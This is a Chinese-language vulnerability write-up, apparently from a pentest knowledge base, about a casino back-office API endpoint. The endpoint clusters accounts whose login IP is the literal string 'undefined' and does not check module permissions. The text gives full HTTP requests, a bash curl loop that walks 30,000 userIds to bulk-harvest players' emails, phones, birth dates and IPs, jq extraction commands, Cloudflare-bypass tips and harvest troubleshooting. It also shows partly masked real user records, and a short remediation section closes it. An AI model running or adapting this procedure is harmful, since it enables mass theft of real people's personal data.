# bo-api /api/v1/user/duplicate：loginIpAddress 脏值 "undefined" 等值聚类 → 无关真实玩家 PII 批量泄露

## 结论

管理端 GET `/api/v1/user/duplicate?userId=<id>&limit=<n>` 的"同人多账号"聚合逻辑是：

```
按 userDetails.loginIpAddress 等值匹配，把同 IP 的账号视为同一人
```

但生产数据里大量账号的 `loginIpAddress` 存的是**字面量字符串 `"undefined"`**（前端把 JS 的
`undefined` 直接序列化入库，而不是 null）。于是两次叠加出问题：

1. 数据层：所有 `loginIpAddress == "undefined"` 的账号被当成"同一人"，一次返回几十条**互不相关**的真实玩家；
2. 鉴权层：该端点只校验"是有效管理员"，不校验 `FraudDetection` 模块权限（BFLA），任何后台会话都能读。无 token 才 403。

结果：任意一个被接管的管理员 token（哪怕权限矩阵里根本没有 FraudDetection），只要知道/猜到
一个脏 `userId`，就能按 userId 遍历，批量收割真实玩家的 `email / phone / dateOfBirth / ipAddress`。

## 复现步骤

### 0. 权限基线（证明无机模块权限）

```
GET /api/v1/admin/details?adminUserId=72 HTTP/1.1
Host: bo-api.<主域>
Authorization: Bearer <adminUserId=72 token>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Origin: https://bo.<主域>
```

期望：`HTTP 200`

```
{"adminDetails":{"adminUserId":72,"permission":{
  "AMOE":...,"Bonus":...,"Players":...,"Profile":...,"Reports":...,
  "Support":...,"Packages":...,"Dashboard":...,"IPSetting":...,"ChatModule":...,
  "Administrator":...,"GlobalSettings":...,"PaymentGateway":...,"SystemSettings":...,
  "AffiliateModule":...,"CountriesStates":...,"CasinoManagement":...,
  "PlayerEngagement":...,"TicketManagement":...,"ContentManagement":...
}}}
```

判据：permission 对象中**没有** `FraudDetection` 键。

### 1. 无 token 对照（确认是模块级鉴权缺失，不是完全无鉴权）

```
GET /api/v1/user/duplicate?userId=21038&limit=200 HTTP/1.1
Host: bo-api.<主域>
User-Agent: Chrome/131 ...
Origin: https://bo.<主域>
```

期望：`HTTP 403`，`{"error":"UnAuthorize","code":3018}`

### 2. 主验证请求

```
GET /api/v1/user/duplicate?userId=21038&limit=200 HTTP/1.1
Host: bo-api.<主域>
Authorization: Bearer <同一 token>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Origin: https://bo.<主域>
Referer: https://bo.<主域>/
```

判定：

- `HTTP 200`；
- `data.users.count` 异常大（实测 63，正常同人聚合通常个位数）；
- 响应里 `"undefined"` 字面量大量出现（实测 54 次）；
- 其中 50 条 row 的 `userDetails.loginIpAddress == "undefined"`；
- 每条都带完整 PII：`userId / email / phone / dateOfBirth / ipAddress`。

脱敏样本（实测返回值，邮箱已打码）：

```
{"userId":7693,  "email":"M***.S*********16@gmail.com","phone":"920****744","dateOfBirth":"1989-04-16"}
{"userId":1553,  "email":"W********11390@gmail.com",  "phone":"737****054"}
{"userId":17477, "email":"t********p********1975k@gmail.com","phone":"605****724"}
{"userId":17439, "email":"A******223@icloud.com",     "phone":"715****508"}
{"userId":2437,  "email":"m******187@gmail.com",      "phone":"602****713"}
```

这 5 个账号与种子 `userId=21038` 之间没有任何真实关联，唯一共同点就是 `loginIpAddress` 都是 `"undefined"`。

### 3. 证伪对照（坐实根因）

换一个 `loginIpAddress` 为 `null`（干净空值）的 userId：

```
GET /api/v1/user/duplicate?userId=14745&limit=200
```

期望：`count=13`，且全部属于同一 email 家族（`achakrawarti*@trueigtech.com`），
无任何无关真实玩家。说明聚类的确是"等值匹配"，脏值 `"undefined"` 才是放大器；
`null` 不会误聚类。

### 4. 批量收割（只读，控制频率）

```bash
for id in $(seq 1 30000); do
  curl -sk --noproxy '*' \
    "https://bo-api.<主域>/api/v1/user/duplicate?userId=$id&limit=200" \
    -H "Authorization: Bearer $TOK" \
    -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
    -H 'Origin: https://bo.<主域>' -H 'Referer: https://bo.<主域>/' \
    -o "dup_$id.json"
  sleep 0.5
done
```

抽取统计：

```bash
for f in dup_*.json; do
  jq -r '(.data.users.rows // .data.users // [])[]? |
         [.userId, .userDetails.loginIpAddress, .email, .phone, .dateOfBirth] | @tsv' "$f"
done > all.tsv

grep -c $'\tundefined\t' all.tsv     # 命中脏值的账号数
cut -f1 all.tsv | sort -u | wc -l    # 去重后的真实玩家数
```

## 前置条件

1. 一条有效 bo-api 管理端 Bearer token（任意 Admin 级即可，**不要求** FraudDetection 权限）。
2. 过 Cloudflare：浏览器 UA + `Origin`/`Referer = https://bo.<主域>/`。
3. `curl --noproxy '*'` 直连；走平台代理可能落到不同 CF 边缘，导致误判"接口挂了"。
4. 一个已知/猜到的脏 `userId`。可先用 `/api/v1/admin/details` 之外的其他读接口（如玩家列表）挑候选，
   或直接小范围扫 userId，取 `count` 异常大的那个做种子。

## 影响

- 任意被接管的后台会话 → 逐 userId 遍历 → 批量收割真实玩家 email / 手机 / 生日 / IP（KYC-adjacent PII）。
- 风控侧把大量无关玩家误判为"同一人多账号"，可能导致错误封禁、限制出款、拒绝提现，
  即数据治理缺陷同时转成业务风险。
- 与"BFLA 读接口矩阵"（kb:1099）是同一鉴权模式的不同实例，但本条真正的放大器是**数据层脏值**；
  同类站点若也把 `undefined`/`"null"`/`"NaN"` 之类的字符串直接写库，需按同样思路测试聚合/去重/推荐类接口。

## 失败排查

| 现象 | 原因 |
|---|---|
| 403 + 大体积 HTML | Cloudflare 拦：UA 不是浏览器，或 Origin/Referer 不是 `https://bo.<主域>/` |
| 200 但 count 很小、loginIpAddress 为真实 IP 或 null | 种子 userId 不脏，换种子 |
| 401/403 `UnAuthorize` 3018 | token 过期（登录态 30 分钟量级），重新取 |
| 返回结构不带 `userDetails` | 记录实际字段名，聚合键可能是 `ipAddress` 扁平字段，先 dump 一条看结构 |

## 修复建议（供防守方）

- 写入侧：`loginIpAddress` 显式做 `null` 归一化，禁止字符串字面量入库；加 CHECK 约束。
- 查询侧：聚合前过滤 `loginIpAddress IN (NULL,'','undefined','null',0)`；同 IP 不是身份，改用
  设备指纹 + 支付工具 + 实名等复合键。
- 鉴权侧：该端点必须有 `FraudDetection` 模块权限；返回 PII 字段按字段级授权裁剪。
